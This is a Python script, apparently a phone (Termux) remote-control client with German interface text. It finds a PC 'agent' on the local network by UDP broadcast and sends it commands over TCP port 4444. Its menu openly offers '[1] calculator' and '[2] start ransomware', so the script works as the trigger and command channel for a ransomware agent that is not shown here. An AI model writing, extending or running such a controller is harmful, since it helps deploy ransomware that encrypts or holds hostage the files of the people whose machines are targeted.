#!/usr/bin/env python3
# vesanus remote - termux client
import os, socket, sys, shutil, time

R = "\033[0m"
RED = "\033[38;5;196m"
DIM = "\033[38;5;124m"
B = "\033[1m"

PORT, DISC = 4444, 4445
CFG = os.path.expanduser("~/.vesanus_pc")

ART = [
 " ▌ ▐·▄▄▄ ..▄▄ ·  ▄▄▄·  ▐ ▄ ▄• ▌▄▄ · ",
 "▪█·█▌▀▄.▀·▐█ ▀. ▐█ ▀█ •█▌▐██▪██▌▐█ ▀. ",
 "▐█▐█•▐▀▀▪▄▄▀▀▀█▄▄█▀▀█ ▐█▐▐▌█▌▐█▌▄▀▀▀█▄",
 " ███ ▐█▄▄▌▐█▄▪▐█▐█ ▪▐▌██▐█▌▐█▄█▌▐█▄▪▐█",
 ". ▀   ▀▀▀  ▀▀▀▀  ▀  ▀ ▀▀ █▪ ▀▀▀  ▀▀▀▀  ",
]


def w():
    return shutil.get_terminal_size((60, 30)).columns


def clear():
    print("\033[H\033[2J", end="")


def ctr(s, col=RED):
    print(col + " " * max(0, (w() - len(s)) // 2) + s + R)


def local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close(); return ip
    except Exception:
        return None


def discover():
    targets = {"255.255.255.255"}
    ip = local_ip()
    if ip and ip.count(".") == 3:
        targets.add(ip.rsplit(".", 1)[0] + ".255")
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    s.settimeout(0.8)
    found = []
    for _ in range(4):
        for t in targets:
            try:
                s.sendto(b"VESANUS_DISCOVER", (t, DISC))
            except Exception:
                pass
        try:
            while True:
                d, a = s.recvfrom(64)
                if d.startswith(b"VESANUS_HERE") and a[0] not in found:
                    found.append(a[0])
        except socket.timeout:
            pass
        if found:
            break
    s.close()
    return found


def alive(ip):
    try:
        c = socket.create_connection((ip, PORT), 2)
        c.sendall(b"ping"); r = c.recv(16); c.close()
        return r.startswith(b"ok")
    except Exception:
        return False


def resolve():
    if os.path.exists(CFG):
        old = open(CFG).read().strip().split(":")[0]
        if old and alive(old):
            return old
    for ip in discover():
        if alive(ip):
            open(CFG, "w").write(f"{ip}:{PORT}")
            return ip
    return None


def send(ip, cmd):
    try:
        c = socket.create_connection((ip, PORT), 4)
        c.sendall(cmd.encode()); c.recv(64); c.close()
        return True
    except Exception as e:
        return str(e)


def screen(ip, note=""):
    clear()
    print("\n" * 2, end="")
    for l in ART:
        ctr(l, RED + B)
    print()
    ctr("remote", DIM)
    print()
    ctr("[1]  calculator")
    ctr("[2]  start ransomware")
    print()
    ctr("pc " + (ip or "---"), DIM)
    if note:
        print(); ctr(note, DIM)
    print()
    ctr("> ", DIM)
    print(RED + B, end="")


def main():
    ip = None
    note = "suche pc ..."
    while ip is None:
        screen(ip, note)
        print(R, end="")
        ip = resolve()
        if ip is None:
            note = "kein pc gefunden - enter = nochmal, oder ip:port eingeben"
            clear(); print("\n\n"); ctr("kein pc im netz gefunden", RED)
            print(); ctr("agent am pc gestartet? gleiches wlan?", DIM)
            print(); ctr("enter = neu suchen", DIM)
            ctr("oder ip eingeben:", DIM)
            print(RED + "  > " + R, end="")
            a = input().strip()
            if a:
                if ":" not in a:
                    a += f":{PORT}"
                open(CFG, "w").write(a)
                ip = a.split(":")[0]
            else:
                ip = None

    while True:
        screen(ip)
        c = input().strip()
        if c not in ("1", "2"):
            continue
        r = send(ip, c)
        if r is True:
            screen(ip, "gesendet: " + ("rechner" if c == "1" else "ransomware"))
        else:
            screen(ip, "fehler: " + str(r))
            ip = None
            while ip is None:
                ip = resolve()
                if ip is None:
                    screen(None, "kein pc - enter = neu suchen")
                    input()
        print(R, end="")
        input()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(R + "\n")
